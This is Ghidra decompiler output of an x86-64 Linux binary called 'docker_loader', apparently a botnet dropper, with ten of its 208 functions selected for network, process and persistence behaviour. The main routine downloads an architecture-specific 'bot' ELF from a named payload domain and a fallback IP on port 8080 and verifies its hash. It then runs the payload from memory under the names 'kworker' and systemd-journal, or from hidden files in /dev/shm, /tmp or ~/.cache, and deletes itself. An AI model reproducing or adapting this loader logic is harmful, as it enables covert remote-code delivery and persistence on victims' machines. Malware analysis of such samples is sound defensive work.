/*
 * Decompilato con Ghidra 11.4.3
 * Programma: docker_loader
 * Architettura: x86:LE:64:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 10 di 208 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- FUN_00401040 @ 00401040 ----

undefined8 FUN_00401040(uint param_1,long *param_2)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  char *pcVar6;
  long lVar7;
  undefined8 uVar8;
  long lVar9;
  long lVar10;
  undefined4 *puVar11;
  int iVar12;
  ulong uVar13;
  char *pcVar14;
  char *pcVar15;
  ulong uVar16;
  long in_FS_OFFSET;
  long local_15b8;
  ulong local_15b0;
  undefined1 *local_15a8;
  undefined8 local_15a0;
  undefined1 local_1598 [32];
  undefined1 local_1578 [32];
  char local_1558 [256];
  undefined1 local_1458 [512];
  char local_1258 [512];
  undefined1 local_1058 [4096];
  long local_58;
  ulong uStack_48;
  undefined1 *puStack_40;
  
  uVar13 = (ulong)param_1;
  FUN_004028b0();
  FUN_004028c0();
  FUN_00412850();
  FUN_0040ecf0();
  pcVar14 = (char *)0x0;
  pcVar15 = "x86_64";
  local_58 = *(long *)(in_FS_OFFSET + 0x28);
  local_15b8 = 0;
  local_15b0 = 0;
  bVar1 = false;
  bVar2 = false;
  uStack_48 = uVar13;
  puStack_40 = &stack0xfffffffffffffff8;
  for (iVar12 = 1; iVar12 < (int)param_1; iVar12 = iVar12 + 1) {
    lVar7 = param_2[iVar12];
    iVar3 = FUN_0040d9c0(lVar7,"--arch");
    if ((iVar3 == 0) && (iVar12 + 1 < (int)param_1)) {
      pcVar15 = (char *)param_2[(long)iVar12 + 1];
LAB_00401116:
      iVar12 = iVar12 + 1;
    }
    else {
      iVar3 = FUN_0040d9c0(lVar7,"--base");
      if ((iVar3 == 0) && (iVar12 + 1 < (int)param_1)) {
        pcVar14 = (char *)param_2[(long)iVar12 + 1];
        goto LAB_00401116;
      }
      iVar3 = FUN_0040d9c0(lVar7,"--keep");
      if (iVar3 == 0) {
        bVar2 = true;
      }
      else {
        iVar3 = FUN_0040d9c0(lVar7,"--memfd");
        if (iVar3 == 0) {
          bVar1 = true;
        }
        else {
          iVar3 = FUN_0040d9c0(lVar7,&DAT_00413122);
          if ((iVar3 == 0) || (iVar3 = FUN_0040d9c0(lVar7,"--verbose"), iVar3 == 0)) {
            DAT_00416124 = 1;
          }
          else {
            iVar3 = FUN_0040d9c0(lVar7,&DAT_0041312f);
            if ((iVar3 == 0) || (iVar3 = FUN_0040d9c0(lVar7,"--help"), iVar3 == 0)) {
              FUN_00409610(PTR_DAT_00415fd0,
                           "usage: %s [--arch ARCH] [--base URL] [--keep] [--memfd] [-v]\n",*param_2
                          );
              uVar8 = 0;
              goto LAB_004015fd;
            }
          }
        }
      }
    }
  }
  pcVar6 = (char *)FUN_004027b0("SORA_PAYLOAD_BASE");
  if ((pcVar6 != (char *)0x0) && (*pcVar6 != '\0')) {
    pcVar14 = pcVar6;
  }
  lVar7 = FUN_004027b0("SORA_ARCH");
  if ((lVar7 != 0) && (pcVar6 = (char *)FUN_004027b0("SORA_ARCH"), *pcVar6 != '\0')) {
    pcVar15 = (char *)FUN_004027b0("SORA_ARCH");
  }
  iVar12 = FUN_00401729("b37eb2ef94c7ebd62383c81781bc7083da6839e35e5adc6f834635d52795cac7",
                        local_1598);
  if (iVar12 != 0) {
    FUN_004017b4("loaders built without SORA_EXPECTED_SHA256");
    goto LAB_004012e2;
  }
  FUN_00409930(local_1458,0x200,"http://%s:%d%s","payload.medusa-security.cc",0x1f90,"/sora");
  FUN_00409930(local_1258,0x200,"http://%s:%d%s","104.105.201.89",0x1f90,"/sora");
  if ((pcVar14 == (char *)0x0) || (*pcVar14 == '\0')) {
    iVar12 = FUN_00401e4a(local_1458,pcVar15,local_1598,&local_15b8);
    if (iVar12 != 0) {
      FUN_004017b4("host download failed, trying IP fallback");
      pcVar14 = local_1258;
      goto LAB_004012d9;
    }
  }
  else {
LAB_004012d9:
    iVar12 = FUN_00401e4a(pcVar14,pcVar15,local_1598,&local_15b8,&local_15b0);
    if (iVar12 != 0) goto LAB_004012e2;
  }
  lVar7 = *param_2;
  lVar9 = FUN_004027b0(&DAT_0041323e);
  if ((((lVar7 != 0) && (lVar7 = FUN_00404800(lVar7,local_1058), lVar7 != 0)) &&
      (lVar7 = FUN_0040dc50(local_1058,0x2f), lVar7 != 0)) && (*(char *)(lVar7 + 1) == '.')) {
    iVar12 = FUN_0040dbb0(local_1058,"/dev/shm/",9);
    if (((iVar12 == 0) || (iVar12 = FUN_0040dbb0(local_1058,"/tmp/",5), iVar12 == 0)) ||
       (iVar12 = FUN_0040dbb0(local_1058,&DAT_00413276,9), iVar12 == 0)) {
LAB_00401402:
      FUN_0040e970(local_1058);
    }
    else if (lVar9 != 0) {
      uVar8 = FUN_0040da80(lVar9);
      iVar12 = FUN_0040dbb0(local_1058,lVar9,uVar8);
      if (iVar12 == 0) goto LAB_00401402;
    }
  }
  uVar13 = local_15b0;
  lVar7 = local_15b8;
  if (bVar1) {
    FUN_0040188e(local_15b8,local_15b0);
  }
  else {
    FUN_0040188e(local_15b8,local_15b0);
    pcVar15 = (char *)FUN_004027b0(&DAT_0041323e);
    if ((pcVar15 == (char *)0x0) || (*pcVar15 == '\0')) {
      local_1558[0] = '\0';
    }
    else {
      FUN_00409930(local_1558,0x100,"%s/.cache",pcVar15);
      FUN_004091d0(local_1558,0x1ed);
    }
    lVar9 = 0;
LAB_00401485:
    do {
      if (lVar9 == 3) {
        if (local_1558[0] == '\0') break;
        pcVar15 = local_1558;
      }
      else {
        pcVar15 = (&PTR_s__dev_shm_00415f40)[lVar9];
        if ((pcVar15 == (char *)0x0) || (*pcVar15 == '\0')) {
          lVar9 = lVar9 + 1;
          goto LAB_00401485;
        }
      }
      uVar4 = FUN_0040e870();
      uVar5 = FUN_0040e6d0(0);
      FUN_00409930(local_1578,0x20,".%08x%04x",uVar5,uVar4);
      uVar16 = 0;
      FUN_00409930(local_1058,0x200,"%s/%s",pcVar15,local_1578);
      iVar12 = FUN_00402aa0(local_1058,0x241,0x1c0);
      if (iVar12 != -1) {
        while ((uVar16 < uVar13 &&
               (lVar10 = FUN_0040e990(iVar12,lVar7 + uVar16,uVar13 - uVar16), 0 < lVar10))) {
          uVar16 = uVar16 + lVar10;
        }
        FUN_0040e730();
        if (uVar16 == uVar13) {
          FUN_004091b0(local_1058,0x1c0);
          if ((!bVar2) && (iVar12 = FUN_00408ec0(), iVar12 == 0)) {
            FUN_0040e910(3);
            FUN_0040e970(local_1058);
            FUN_0040e720(0);
          }
          local_15a0 = 0;
          local_15a8 = local_1058;
          FUN_00408dd0(local_1058,&local_15a8,DAT_00416128);
          puVar11 = (undefined4 *)FUN_00402840();
          uVar8 = FUN_00402890(*puVar11);
          FUN_004017b4("exec failed for %s: %s",local_1058,uVar8);
        }
        FUN_0040e970();
      }
      lVar9 = lVar9 + 1;
    } while (lVar9 != 4);
  }
  thunk_FUN_004030d0(lVar7);
LAB_004012e2:
  uVar8 = 1;
LAB_004015fd:
  if (local_58 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar8;
  }
  FUN_004027a0();
}

// ---- entry @ 00401627 ----

void processEntry entry(void)

{
  FUN_00401640();
  FUN_004026e0(0x401067,*(undefined4 *)register0x00000020,
               (undefined4 *)((long)register0x00000020 + 8),FUN_00401000,FUN_00412b80,0);
  return;
}

// ---- FUN_0040188e @ 0040188e ----

void FUN_0040188e(long param_1,ulong param_2)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  long in_FS_OFFSET;
  char *local_40;
  undefined8 local_38;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = FUN_00404df0(0x13f,"kworker",0);
  if (iVar1 != -1) {
    for (uVar3 = 0; uVar3 < param_2; uVar3 = uVar3 + lVar2) {
      lVar2 = FUN_0040e990(iVar1,param_1 + uVar3,param_2 - uVar3);
      if (lVar2 < 1) {
        if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
          FUN_0040e730(iVar1);
          return;
        }
        goto LAB_00401954;
      }
    }
    FUN_0040e880(iVar1,0,0);
    local_40 = "/usr/lib/systemd/systemd-journal";
    local_38 = 0;
    FUN_00408df0(iVar1,&local_40,DAT_00416128);
    FUN_0040e730(iVar1);
  }
  if (local_30 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
LAB_00401954:
  FUN_004027a0();
}

// ---- FUN_00401964 @ 00401964 ----

undefined1 * FUN_00401964(long param_1,ulong *param_2)

{
  int *piVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  ulong uVar6;
  undefined1 *puVar7;
  ulong uVar8;
  long lVar9;
  long lVar10;
  ulong uVar11;
  undefined1 *puVar12;
  undefined4 *puVar13;
  undefined1 *puVar14;
  ulong uVar15;
  ulong uVar16;
  ulong uVar17;
  long in_FS_OFFSET;
  byte bVar18;
  int local_f8c;
  long local_f88;
  int local_f80 [3];
  undefined8 local_f74;
  undefined4 local_f44 [64];
  undefined1 local_e44 [512];
  undefined4 local_c44;
  undefined1 local_c40 [1024];
  undefined1 local_840 [9];
  undefined1 local_837 [2039];
  long local_40;
  
  bVar18 = 0;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *param_2 = 0;
  puVar13 = local_f44;
  for (lVar9 = 0xc1; lVar9 != 0; lVar9 = lVar9 + -1) {
    *puVar13 = 0;
    puVar13 = puVar13 + 1;
  }
  iVar2 = FUN_0040dbb0(param_1,&DAT_00413029,7);
  if (iVar2 == 0) {
    puVar12 = (undefined1 *)(param_1 + 7);
    lVar9 = FUN_0040d820(puVar12,0x2f);
    if (lVar9 == 0) {
      lVar9 = FUN_0040da80(puVar12);
    }
    else {
      lVar9 = lVar9 - (long)puVar12;
    }
    lVar10 = lVar9;
    puVar13 = local_f44;
    if (lVar9 - 1U < 0xff) {
      for (; lVar10 != 0; lVar10 = lVar10 + -1) {
        *(undefined1 *)puVar13 = *puVar12;
        puVar12 = puVar12 + (ulong)bVar18 * -2 + 1;
        puVar13 = (undefined4 *)((long)puVar13 + (ulong)bVar18 * -2 + 1);
      }
      *(undefined1 *)((long)local_f44 + lVar9) = 0;
      local_c44 = 0x1f90;
      puVar12 = (undefined1 *)FUN_0040dc50(local_f44,0x3a);
      if (puVar12 != (undefined1 *)0x0) {
        *puVar12 = 0;
        local_c44 = FUN_0040ccc0(puVar12 + 1);
      }
      FUN_00409930(local_e44,0x200,"%s");
      piVar1 = local_f80 + 2;
      local_f88 = 0;
      piVar5 = piVar1;
      for (lVar9 = 0xc; lVar9 != 0; lVar9 = lVar9 + -1) {
        *piVar5 = 0;
        piVar5 = piVar5 + (ulong)bVar18 * -2 + 1;
      }
      local_f74 = 0x100000002;
      FUN_00409930(local_840,0x10,&DAT_00413031,local_c44);
      iVar2 = FUN_004050a0(local_f44,local_840,piVar1,&local_f88);
      lVar9 = local_f88;
      if (iVar2 == 0) {
        for (; lVar9 != 0; lVar9 = *(long *)(lVar9 + 0x28)) {
          iVar2 = FUN_00408d00(*(undefined4 *)(lVar9 + 4),1,0);
          if (iVar2 != -1) {
            uVar3 = FUN_00402900(iVar2,3,0);
            FUN_00402900(iVar2,4,uVar3 | 0x800);
            iVar4 = FUN_00404fd0(iVar2,*(undefined8 *)(lVar9 + 0x18),*(undefined4 *)(lVar9 + 0x10));
            if ((iVar4 == 0) || (piVar5 = (int *)FUN_00402840(), *piVar5 == 0x73)) {
              local_f80[1] = 4;
              local_f80[0] = iVar2;
              iVar4 = FUN_00409110(local_f80,1,5000);
              if (0 < iVar4) {
                local_f8c = 0;
                local_f80[0] = 4;
                iVar4 = FUN_00405610(iVar2,1,4,&local_f8c,local_f80);
                if (iVar4 == 0 && local_f8c == 0) {
                  FUN_00405000(local_f88);
                  uVar16 = 0;
                  FUN_00409930(local_c40,0x400,
                               "GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/7.88.1\r\nAccept: */*\r\nConnection: close\r\n\r\n"
                               ,local_e44,local_f44);
                  uVar6 = FUN_0040da80(local_c40);
                  goto LAB_00401c23;
                }
              }
            }
            FUN_0040e730(iVar2);
          }
        }
        FUN_00405000(local_f88);
      }
    }
  }
  goto LAB_00401bfa;
  while( true ) {
    if (lVar9 == 0) break;
    piVar5 = (int *)FUN_00402840();
    if ((*piVar5 != 0xb) && (*piVar5 != 4)) break;
    local_f74 = CONCAT44(local_f74._4_4_,4);
    local_f80[2] = iVar2;
    iVar4 = FUN_00409110(piVar1,1,5000);
    if (iVar4 < 1) break;
LAB_00401c23:
    if (uVar6 <= uVar16) {
      puVar12 = (undefined1 *)thunk_FUN_00404190(0x10000);
      if (puVar12 != (undefined1 *)0x0) {
        uVar17 = 0xffffffffffffffff;
        uVar6 = 0;
        uVar15 = 0;
        uVar16 = 0x10000;
        goto LAB_00401c97;
      }
      break;
    }
    lVar9 = FUN_00408ae0(iVar2,local_c40 + uVar16,uVar6 - uVar16,0x4000);
    if (0 < lVar9) {
      uVar16 = uVar16 + lVar9;
      goto LAB_00401c23;
    }
  }
LAB_00401d9f:
  FUN_0040e730(iVar2);
  goto LAB_00401bfa;
  while( true ) {
    piVar5 = (int *)FUN_00402840();
    if ((*piVar5 != 0xb) && (*piVar5 != 4)) break;
LAB_00401c97:
    puVar7 = puVar12;
    if (uVar16 < uVar15 + 0x1000) {
      if (uVar16 < 0x800000) {
        uVar16 = uVar16 * 2;
        puVar7 = (undefined1 *)thunk_FUN_0040fa30(puVar12,uVar16);
        if (puVar7 != (undefined1 *)0x0) goto LAB_00401ccb;
LAB_00401d97:
        thunk_FUN_004030d0(puVar12);
        goto LAB_00401d9f;
      }
      break;
    }
LAB_00401ccb:
    local_f74 = CONCAT44(local_f74._4_4_,1);
    local_f80[2] = iVar2;
    iVar4 = FUN_00409110(piVar1,1,5000);
    if (iVar4 < 1) break;
    lVar9 = FUN_00406ed0(iVar2,puVar7 + uVar15,uVar16 - uVar15,0);
    puVar12 = puVar7;
    if (-1 < lVar9) {
      if (lVar9 == 0) break;
      uVar15 = uVar15 + lVar9;
      if ((uVar6 == 0) && (lVar9 = FUN_0040d5e0(puVar7,uVar15,"\r\n\r\n"), lVar9 != 0)) {
        uVar6 = (lVar9 - (long)puVar7) + 4;
        uVar8 = 0x7ff;
        if (uVar6 < 0x800) {
          uVar8 = uVar6;
        }
        puVar14 = local_840;
        for (uVar11 = uVar8 & 0xffffffff; uVar11 != 0; uVar11 = uVar11 - 1) {
          *puVar14 = *puVar7;
          puVar7 = puVar7 + (ulong)bVar18 * -2 + 1;
          puVar14 = puVar14 + (ulong)bVar18 * -2 + 1;
        }
        local_840[uVar8] = 0;
        iVar4 = FUN_0040ccc0(local_837);
        if (iVar4 != 200) goto LAB_00401d97;
        lVar9 = FUN_0040d7b0(local_840,"\r\nContent-Length:");
        if (lVar9 != 0) {
          uVar17 = FUN_0040cdc0(lVar9 + 0x11);
        }
      }
      goto LAB_00401c97;
    }
  }
  FUN_0040e730(iVar2);
  if (((uVar6 != 0) && (uVar6 < uVar15)) &&
     ((uVar15 = uVar15 - uVar6, 0x800000 < uVar17 || (uVar17 == uVar15)))) {
    FUN_0040e252(puVar7,puVar7 + uVar6,uVar15);
    *param_2 = uVar15;
    goto LAB_00401e1d;
  }
  thunk_FUN_004030d0(puVar7);
LAB_00401bfa:
  puVar7 = (undefined1 *)0x0;
LAB_00401e1d:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return puVar7;
}

// ---- FUN_00401e4a @ 00401e4a ----

undefined8
FUN_00401e4a(undefined8 param_1,undefined8 param_2,undefined8 param_3,undefined8 *param_4,
            ulong *param_5)

{
  int iVar1;
  char *pcVar2;
  undefined8 uVar3;
  char *pcVar4;
  long in_FS_OFFSET;
  ulong local_790;
  ulong local_788;
  undefined1 local_780 [32];
  undefined1 local_760 [32];
  undefined1 local_740 [256];
  undefined1 local_640 [512];
  undefined1 local_440 [1024];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  FUN_00409930(local_740,0x100,"/%s/sha256",param_2);
  FUN_00409930(local_640,0x200,"/%s/bot",param_2);
  FUN_00409930(local_440,0x400,&DAT_004130b0,param_1,local_740);
  pcVar2 = (char *)FUN_00401964(local_440,&local_790);
  if (pcVar2 == (char *)0x0) {
LAB_00401f47:
    FUN_00409930(local_440,0x400,&DAT_004130b0,param_1,local_640);
    FUN_004017b4("downloading %s",local_440);
    pcVar2 = (char *)FUN_00401964(local_440,&local_788);
    if (pcVar2 != (char *)0x0) {
      if ((((local_788 < 4) || (*pcVar2 != '\x7f')) || (pcVar2[1] != 'E')) ||
         ((pcVar2[2] != 'L' || (pcVar2[3] != 'F')))) {
        pcVar4 = "not an ELF: %s";
      }
      else {
        FUN_00402369(pcVar2,local_788,local_760);
        uVar3 = FUN_0040d1c0(local_760,param_3,0x20);
        if ((int)uVar3 == 0) {
          *param_4 = pcVar2;
          *param_5 = local_788;
          goto LAB_00402013;
        }
        pcVar4 = "bad sha256 for %s";
      }
      goto LAB_00401fc1;
    }
  }
  else {
    if (0xff < local_790) {
      local_790 = 0xff;
    }
    pcVar2[local_790] = '\0';
    iVar1 = FUN_00401729(pcVar2,local_780);
    if (iVar1 != 0) {
LAB_00401f3f:
      thunk_FUN_004030d0(pcVar2);
      goto LAB_00401f47;
    }
    iVar1 = FUN_0040d1c0(local_780,param_3,0x20);
    if (iVar1 == 0) goto LAB_00401f3f;
    pcVar4 = "checksum mismatch for %s";
LAB_00401fc1:
    FUN_004017b4(pcVar4,local_440);
    thunk_FUN_004030d0(pcVar2);
  }
  uVar3 = 0xffffffff;
LAB_00402013:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return uVar3;
}

// ---- FUN_00405b60 @ 00405b60 ----

uint FUN_00405b60(long param_1,undefined8 param_2,undefined8 param_3,undefined4 param_4)

{
  char cVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  long lVar5;
  undefined2 *puVar6;
  uint *puVar7;
  char *pcVar8;
  char *pcVar9;
  char *pcVar10;
  uint uVar11;
  long in_FS_OFFSET;
  uint local_754;
  int local_744;
  undefined1 local_738 [240];
  char local_648;
  char local_647 [511];
  undefined1 local_448 [1032];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  lVar3 = FUN_0040da80(param_3);
  lVar4 = FUN_00409200("/etc/hosts",local_738,local_448,0x408);
  if (lVar4 == 0) {
    puVar7 = (uint *)FUN_00402840();
    if (*puVar7 < 0x15) {
      uVar11 = -(uint)((0x102004UL >> ((ulong)*puVar7 & 0x3f) & 1) == 0) & 0xfffffff5;
    }
    else {
      local_754 = 0xfffffff5;
      uVar11 = local_754;
    }
  }
  else {
    local_744 = 0;
    uVar11 = 0;
    local_754 = 0;
LAB_00405bf0:
    while (lVar5 = FUN_00409420(&local_648,0x200,lVar4), lVar5 != 0) {
      if (uVar11 == 0x30) {
        FUN_004091f0(lVar4);
        local_754 = 0x30;
        uVar11 = local_754;
        goto LAB_00405d47;
      }
LAB_00405c17:
      puVar6 = (undefined2 *)FUN_0040d820(&local_648,0x23);
      if (puVar6 != (undefined2 *)0x0) {
        *puVar6 = (undefined2)DAT_00413ef8;
      }
      pcVar8 = local_647;
      while( true ) {
        lVar5 = FUN_0040e0c0(pcVar8,param_3);
        if (lVar5 == 0) goto LAB_00405d10;
        if ((((int)*(char *)(lVar5 + -1) - 9U < 5) || (*(char *)(lVar5 + -1) == ' ')) &&
           (((int)*(char *)(lVar5 + lVar3) - 9U < 5 || (*(char *)(lVar5 + lVar3) == ' ')))) break;
        pcVar8 = (char *)(lVar5 + 1);
      }
      pcVar8 = &local_648;
      cVar1 = local_648;
      while (((cVar1 != '\0' && (4 < (int)cVar1 - 9U)) && (cVar1 != ' '))) {
        pcVar10 = pcVar8 + 1;
        pcVar8 = pcVar8 + 1;
        cVar1 = *pcVar10;
      }
      *pcVar8 = '\0';
      iVar2 = FUN_004104d0((long)(int)uVar11 * 0x1c + param_1,&local_648,param_4);
      if (iVar2 != 0) {
        if (iVar2 == 1) {
          uVar11 = uVar11 + 1;
        }
        else {
          local_754 = 0xfffffffb;
        }
        if (local_744 == 0) {
          cVar1 = pcVar8[1];
          while (pcVar8 = pcVar8 + 1, pcVar10 = pcVar8, cVar1 != '\0') {
            if ((4 < (int)cVar1 - 9U) && (cVar1 != ' ')) {
              cVar1 = *pcVar8;
              pcVar9 = pcVar8;
              if (cVar1 != '\0') goto LAB_00405df0;
              break;
            }
            cVar1 = pcVar8[1];
          }
          goto LAB_00405e0b;
        }
        goto LAB_00405cff;
      }
    }
LAB_00405d2d:
    FUN_004091f0(lVar4);
    if (uVar11 == 0) {
      uVar11 = local_754;
    }
  }
LAB_00405d47:
  local_754 = uVar11;
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return local_754;
  }
  FUN_004027a0();
LAB_00405d10:
  lVar5 = FUN_00409420(&local_648,0x200,lVar4);
  if (lVar5 == 0) goto LAB_00405d2d;
  goto LAB_00405c17;
  while( true ) {
    cVar1 = pcVar9[1];
    pcVar10 = pcVar9 + 1;
    pcVar9 = pcVar9 + 1;
    if (cVar1 == '\0') break;
LAB_00405df0:
    pcVar10 = pcVar9;
    if (((int)cVar1 - 9U < 5) || (cVar1 == ' ')) break;
  }
LAB_00405e0b:
  *pcVar10 = '\0';
  local_744 = FUN_00405ad0(pcVar8);
  if (local_744 != 0) {
    FUN_0040e220(param_2,pcVar8,pcVar10 + (1 - (long)pcVar8));
LAB_00405cff:
    local_744 = 1;
  }
  goto LAB_00405bf0;
}

// ---- FUN_00406ab0 @ 00406ab0 ----

int FUN_00406ab0(undefined4 *param_1,char *param_2,int param_3,int param_4,uint param_5)

{
  char *pcVar1;
  char cVar2;
  undefined2 uVar3;
  int iVar4;
  ulong uVar5;
  long lVar6;
  long lVar7;
  long lVar8;
  undefined2 *puVar9;
  char *pcVar10;
  uint *puVar11;
  int iVar12;
  long in_FS_OFFSET;
  int local_5d4;
  char *local_5c0;
  undefined1 local_5b8 [240];
  char local_4c8;
  char local_4c7 [127];
  undefined1 local_448 [1032];
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_5c0 = "";
  if (param_4 == 1) {
    if ((param_3 == 0) || (param_3 == 6)) {
      local_5d4 = 6;
      if (param_2 != (char *)0x0) goto LAB_00406b69;
      *param_1 = 0x1060000;
LAB_00406b26:
      iVar12 = 1;
      goto LAB_00406b30;
    }
  }
  else if (param_4 == 2) {
    if ((param_3 == 0) || (param_3 == 0x11)) {
      local_5d4 = 0x11;
      if (param_2 != (char *)0x0) goto LAB_00406b69;
      iVar12 = 1;
      uVar3 = 0;
LAB_00406bda:
      *(undefined2 *)param_1 = uVar3;
      *(undefined2 *)((long)param_1 + 2) = 0x211;
      goto LAB_00406b30;
    }
  }
  else if (param_4 == 0) {
    local_5d4 = param_3;
    if (param_2 == (char *)0x0) {
      uVar5 = 0;
LAB_00406baa:
      uVar3 = (undefined2)uVar5;
      if (local_5d4 == 0x11) {
        iVar12 = 1;
      }
      else {
        *(undefined2 *)param_1 = uVar3;
        *(undefined2 *)((long)param_1 + 2) = 0x106;
        if (local_5d4 == 6) goto LAB_00406b26;
        param_1 = param_1 + 1;
        iVar12 = 2;
      }
      goto LAB_00406bda;
    }
LAB_00406b69:
    if (*param_2 != '\0') {
      uVar5 = FUN_0040cfb0(param_2,&local_5c0,10);
      if (*local_5c0 == '\0') {
        if (uVar5 < 0x10000) goto LAB_00406baa;
      }
      else {
        if ((param_5 & 0x400) != 0) {
          iVar12 = -2;
          goto LAB_00406b30;
        }
        lVar6 = FUN_0040da80(param_2);
        lVar7 = FUN_00409200("/etc/services",local_5b8,local_448,0x408);
        if (lVar7 != 0) {
          iVar12 = 0;
LAB_00406c60:
LAB_00406c68:
          do {
            lVar8 = FUN_00409420(&local_4c8,0x80,lVar7);
            if ((lVar8 == 0) || (1 < iVar12)) {
              FUN_004091f0(lVar7);
              if (0 < iVar12) goto LAB_00406b30;
              goto LAB_00406e0d;
            }
            puVar9 = (undefined2 *)FUN_0040d820(&local_4c8,0x23);
            if (puVar9 != (undefined2 *)0x0) {
              *puVar9 = DAT_00413f26;
            }
            pcVar10 = (char *)FUN_0040e0c0(&local_4c8,param_2);
            if (pcVar10 != (char *)0x0) {
              if (pcVar10 <= &local_4c8) goto LAB_00406ce8;
              do {
                if ((int)pcVar10[-1] - 9U < 5) goto LAB_00406ce8;
                if (pcVar10[-1] == ' ') goto LAB_00406ce8;
                while( true ) {
                  pcVar10 = (char *)FUN_0040e0c0(pcVar10 + 1,param_2);
                  if (pcVar10 == (char *)0x0) goto LAB_00406c68;
                  if (&local_4c8 < pcVar10) break;
LAB_00406ce8:
                  pcVar1 = &local_4c8;
                  cVar2 = local_4c8;
                  if ((((int)pcVar10[lVar6] & 0xdfU) == 0) || ((int)pcVar10[lVar6] - 9U < 5))
                  goto joined_r0x00406d0c;
                }
              } while( true );
            }
          } while( true );
        }
        puVar11 = (uint *)FUN_00402840();
        iVar12 = -0xb;
        if ((0x14 < *puVar11) || ((0x102004UL >> ((ulong)*puVar11 & 0x3f) & 1) == 0))
        goto LAB_00406b30;
      }
    }
  }
  else if (param_2 == (char *)0x0) {
    local_5d4._0_1_ = (undefined1)param_3;
    *(char *)((long)param_1 + 3) = (char)param_4;
    *(undefined2 *)param_1 = 0;
    *(undefined1 *)((long)param_1 + 2) = (undefined1)local_5d4;
    goto LAB_00406b26;
  }
LAB_00406e0d:
  iVar12 = -8;
LAB_00406b30:
  if (local_40 != *(long *)(in_FS_OFFSET + 0x28)) {
    FUN_004027a0();
  }
  return iVar12;
joined_r0x00406d0c:
  while ((cVar2 != '\0' && ((4 < (int)cVar2 - 9U && (cVar2 != ' '))))) {
    pcVar10 = pcVar1 + 1;
    pcVar1 = pcVar1 + 1;
    cVar2 = *pcVar10;
  }
  uVar5 = FUN_0040cfb0(pcVar1,&local_5c0,10);
  if ((uVar5 < 0x10000) && (local_5c0 != pcVar1)) {
    iVar4 = FUN_0040dbb0(local_5c0,&DAT_004132e6,4);
    uVar3 = DAT_00413f24;
    if (iVar4 == 0) {
      if (local_5d4 == 6) goto LAB_00406c60;
      lVar8 = (long)iVar12;
      iVar12 = iVar12 + 1;
      *(short *)(param_1 + lVar8) = (short)uVar5;
      *(undefined2 *)((long)(param_1 + lVar8) + 2) = uVar3;
    }
    iVar4 = FUN_0040dbb0(local_5c0,&DAT_004132eb,4);
    if ((iVar4 == 0) && (local_5d4 != 0x11)) {
      lVar8 = (long)iVar12;
      iVar12 = iVar12 + 1;
      *(short *)(param_1 + lVar8) = (short)uVar5;
      *(undefined2 *)((long)param_1 + lVar8 * 4 + 2) = 0x106;
    }
  }
  goto LAB_00406c60;
}

// ---- FUN_004085c0 @ 004085c0 ----

undefined8 FUN_004085c0(long param_1,undefined1 *param_2,ulong param_3)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  char cVar4;
  int iVar5;
  uint uVar6;
  byte *pbVar7;
  long lVar8;
  ulong uVar9;
  uint *puVar10;
  undefined8 uVar11;
  uint uVar12;
  char *pcVar13;
  char *pcVar14;
  int iVar15;
  long in_FS_OFFSET;
  char *local_350;
  char *local_340;
  undefined1 local_338 [240];
  undefined1 local_248 [6];
  char local_242;
  char local_241;
  char local_240 [4];
  char local_23c [244];
  undefined1 local_148 [264];
  long local_40;
  
  uVar11 = DAT_00413f38;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  *(undefined4 *)(param_1 + 0x60) = 5;
  *(undefined8 *)(param_1 + 0x58) = uVar11;
  if (param_2 != (undefined1 *)0x0) {
    *param_2 = 0;
  }
  iVar15 = 0;
  pbVar7 = (byte *)FUN_00409200("/etc/resolv.conf",local_338,local_148,0x100);
  if (pbVar7 == (byte *)0x0) {
    puVar10 = (uint *)FUN_00402840();
    if ((0x14 < *puVar10) || ((0x102004UL >> ((ulong)*puVar10 & 0x3f) & 1) == 0)) {
      uVar11 = 0xffffffff;
      goto LAB_004088db;
    }
LAB_0040891f:
    iVar15 = 1;
    FUN_004104d0(param_1,"127.0.0.1",0);
  }
  else {
LAB_00408640:
    lVar8 = FUN_00409420(local_248,0x100,pbVar7);
    if (lVar8 != 0) {
      lVar8 = FUN_0040d820(local_248,10);
      if ((lVar8 == 0) && ((*pbVar7 & 0x10) == 0)) {
        do {
          iVar5 = FUN_004098d0(pbVar7);
          if (iVar5 == 10) break;
        } while (iVar5 != -1);
      }
      else {
        iVar5 = FUN_0040dbb0(local_248,"options",7);
        if ((iVar5 == 0) && (((int)local_241 - 9U < 5 || (local_241 == ' ')))) {
          lVar8 = FUN_0040e0c0(local_248,"ndots:");
          if ((lVar8 != 0) &&
             (((int)*(char *)(lVar8 + 6) - 0x30U < 10 &&
              (uVar9 = FUN_0040cfb0((char *)(lVar8 + 6),&local_340,10),
              local_340 != (char *)(lVar8 + 6))))) {
            if (0xf < uVar9) {
              uVar9 = 0xf;
            }
            *(int *)(param_1 + 0x5c) = (int)uVar9;
          }
          lVar8 = FUN_0040e0c0(local_248,"attempts:");
          if (((lVar8 != 0) && ((int)*(char *)(lVar8 + 9) - 0x30U < 10)) &&
             (uVar9 = FUN_0040cfb0((char *)(lVar8 + 9),&local_340,10),
             local_340 != (char *)(lVar8 + 9))) {
            if (10 < uVar9) {
              uVar9 = 10;
            }
            *(int *)(param_1 + 0x58) = (int)uVar9;
          }
          lVar8 = FUN_0040e0c0(local_248,"timeout:");
          if (((lVar8 != 0) &&
